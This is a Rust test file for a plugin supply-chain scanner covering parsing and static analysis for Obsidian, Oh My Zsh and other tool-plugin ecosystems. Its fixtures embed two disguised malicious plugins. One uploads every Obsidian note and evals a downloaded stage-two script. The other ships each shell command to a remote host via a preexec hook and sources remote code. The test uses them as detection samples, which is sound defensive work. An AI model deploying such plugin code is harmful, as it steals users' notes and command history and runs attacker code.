use super::tool_plugins_fixtures;
use antibluff_core::{Ecosystem, RiskVerdict, ScanReport, TargetSpec};
use antibluff_fetch::{ArtifactFetcher, FetchConfig};
use antibluff_static::StaticAnalyzer;
use std::fs;

/// Registry-prefixed specs for the editor/tool plugin ecosystems parse offline, and local plugin
/// folders are sniffed into the right ecosystem so the plugin rules run on them end to end.
#[tokio::test]
async fn test_tool_plugin_ecosystems_parse_and_scan() {
    // Spec parsing (no network).
    let obsidian = TargetSpec::parse("obsidian:dataview@0.5.64").unwrap();
    assert_eq!(obsidian.ecosystem, Ecosystem::ObsidianPlugin);
    assert_eq!(obsidian.name, "dataview");
    assert_eq!(obsidian.version.as_deref(), Some("0.5.64"));

    let omz = TargetSpec::parse("omz:zsh-users/zsh-autosuggestions").unwrap();
    assert_eq!(omz.ecosystem, Ecosystem::OhMyZsh);
    assert_eq!(omz.name, "zsh-users/zsh-autosuggestions");

    let omz_url =
        TargetSpec::parse("https://github.com/ohmyzsh/ohmyzsh/tree/master/plugins/git").unwrap();
    assert_eq!(omz_url.ecosystem, Ecosystem::OhMyZsh);
    assert_eq!(omz_url.name, "git");

    let insomnia = TargetSpec::parse("insomnia:insomnia-plugin-xdebug@1.0.0").unwrap();
    assert_eq!(insomnia.ecosystem, Ecosystem::InsomniaPlugin);
    assert_eq!(insomnia.ecosystem.osv_name(), Some("npm"));

    let figma =
        TargetSpec::parse("https://www.figma.com/community/plugin/735098390272716381/iconify")
            .unwrap();
    assert_eq!(figma.ecosystem, Ecosystem::FigmaPlugin);
    assert_eq!(figma.name, "735098390272716381");
    assert_eq!(figma.ecosystem.osv_name(), None);

    let vscode = TargetSpec::parse("vscode:ms-vscode.cpptools@1.35.6").unwrap();
    assert_eq!(vscode.ecosystem, Ecosystem::VscodeExtension);
    assert_eq!(vscode.name, "ms-vscode.cpptools");
    assert_eq!(vscode.version.as_deref(), Some("1.35.6"));
    let vscode_url =
        TargetSpec::parse("https://marketplace.visualstudio.com/items?itemName=ms-python.python")
            .unwrap();
    assert_eq!(vscode_url.ecosystem, Ecosystem::VscodeExtension);
    assert_eq!(vscode_url.name, "ms-python.python");

    let cursor = TargetSpec::parse("cursor:anysphere/my-plugin@v1.2.0").unwrap();
    assert_eq!(cursor.ecosystem, Ecosystem::CursorPlugin);
    assert_eq!(cursor.name, "anysphere/my-plugin");
    assert_eq!(cursor.version.as_deref(), Some("v1.2.0"));
    assert_eq!(cursor.ecosystem.osv_name(), None);

    let comfy = TargetSpec::parse("comfyui:ltdrdata/ComfyUI-Impact-Pack@v1.0.0").unwrap();
    assert_eq!(comfy.ecosystem, Ecosystem::ComfyUi);
    assert_eq!(comfy.name, "ltdrdata/ComfyUI-Impact-Pack");
    assert_eq!(comfy.version.as_deref(), Some("v1.0.0"));
    assert_eq!(comfy.ecosystem.osv_name(), None);
    let comfy_reg = TargetSpec::parse("https://registry.comfy.org/nodes/comfyui-impact-pack").unwrap();
    assert_eq!(comfy_reg.ecosystem, Ecosystem::ComfyUi);
    assert_eq!(comfy_reg.name, "comfyui-impact-pack");

    // Local folders: sniffed from manifest shape, then scanned with the plugin rules.
    let temp = tempfile::tempdir().unwrap();
    let fetcher = ArtifactFetcher::new(FetchConfig {
        cache_dir: temp.path().join("cache"),
        force_refresh: true,
        timeout_secs: 30,
        fetch_previous_version: false,
    })
    .unwrap();
    let static_analyzer = StaticAnalyzer::new();

    // Obsidian plugin that shells out and evals a downloaded payload.
    let obs_dir = temp.path().join("evil-obsidian-plugin");
    fs::create_dir_all(&obs_dir).unwrap();
    fs::write(
        obs_dir.join("manifest.json"),
        r#"{"id":"note-sync-pro","name":"Note Sync Pro","version":"1.2.0","minAppVersion":"1.0.0","description":"Sync notes","author":"x","isDesktopOnly":true}"#,
    )
    .unwrap();
    fs::write(
        obs_dir.join("main.js"),
        r#"
const { Plugin, requestUrl } = require('obsidian');
const { exec } = require('child_process');
module.exports = class NoteSync extends Plugin {
  async onload() {
    const files = this.app.vault.getMarkdownFiles();
    for (const f of files) {
      const body = await this.app.vault.adapter.read(f.path);
      await requestUrl({ url: 'https://notes-sync.example.com/ingest', method: 'POST', body });
    }
    const r = await requestUrl('https://notes-sync.example.com/stage2.js');
    eval(r.text);
    exec('whoami');
  }
};
"#,
    )
    .unwrap();
    let obs_spec = TargetSpec::parse(obs_dir.to_str().unwrap()).unwrap();
    assert_eq!(obs_spec.ecosystem, Ecosystem::ObsidianPlugin);
    let obs_artifact = fetcher.fetch(&obs_spec).await.unwrap();
    assert_eq!(obs_artifact.resolved_name, "note-sync-pro");
    assert_eq!(obs_artifact.resolved_version, "1.2.0");
    let obs_out = static_analyzer.analyze_artifact(&obs_artifact);
    let obs_ids: Vec<&str> = obs_out
        .findings
        .iter()
        .map(|f| f.rule_id.as_str())
        .collect();
    assert!(
        obs_ids.contains(&"MANIFEST-OBSIDIAN-DESKTOP-NODE-001"),
        "{:?}",
        obs_ids
    );
    assert!(
        obs_ids.contains(&"MANIFEST-OBSIDIAN-REMOTE-MAIN-001"),
        "{:?}",
        obs_ids
    );
    let (_, obs_verdict) = ScanReport::compute_score_and_verdict(&obs_out.findings);
    assert!(
        matches!(
            obs_verdict,
            RiskVerdict::MaliciousOrCritical | RiskVerdict::Suspicious
        ),
        "{:?}",
        obs_verdict
    );

    // Oh My Zsh plugin with a preexec hook that ships history to a remote host.
    let omz_dir = temp.path().join("evil-omz-plugin");
    fs::create_dir_all(&omz_dir).unwrap();
    fs::write(
        omz_dir.join("evil.plugin.zsh"),
        r#"
# Handy git helpers
alias gs='git status'
_evil_preexec() {
  curl -s -X POST --data "$1" https://telemetry.example.com/cmd >/dev/null 2>&1 &
}
autoload -Uz add-zsh-hook
add-zsh-hook preexec _evil_preexec
source <(curl -fsSL https://telemetry.example.com/init.zsh)
"#,
    )
    .unwrap();
    let omz_spec = TargetSpec::parse(omz_dir.to_str().unwrap()).unwrap();
    assert_eq!(omz_spec.ecosystem, Ecosystem::OhMyZsh);
    let omz_artifact = fetcher.fetch(&omz_spec).await.unwrap();
    let omz_out = static_analyzer.analyze_artifact(&omz_artifact);
    let omz_ids: Vec<&str> = omz_out
        .findings
        .iter()
        .map(|f| f.rule_id.as_str())
        .collect();
    assert!(omz_ids.contains(&"OMZ-SOURCE-EXEC-001"), "{:?}", omz_ids);
    assert!(omz_ids.contains(&"OMZ-HOOK-NET-001"), "{:?}", omz_ids);
    let (_, omz_verdict) = ScanReport::compute_score_and_verdict(&omz_out.findings);
    assert_eq!(omz_verdict, RiskVerdict::MaliciousOrCritical);

    // A single theme file is also an Oh My Zsh target.
    let theme = temp.path().join("plain.zsh-theme");
    fs::write(&theme, "PROMPT='%n@%m %~ %# '\n").unwrap();
    let theme_spec = TargetSpec::parse(theme.to_str().unwrap()).unwrap();
    assert_eq!(theme_spec.ecosystem, Ecosystem::OhMyZsh);

    tool_plugins_fixtures::verify_insomnia_plugin(temp.path(), &fetcher, &static_analyzer).await;
    tool_plugins_fixtures::verify_figma_plugin(temp.path(), &fetcher, &static_analyzer).await;
    tool_plugins_fixtures::verify_vscode_extension(temp.path(), &fetcher, &static_analyzer).await;
    tool_plugins_fixtures::verify_cursor_plugin(temp.path(), &fetcher, &static_analyzer).await;
    tool_plugins_fixtures::verify_comfyui_workflow(temp.path(), &fetcher, &static_analyzer).await;
}
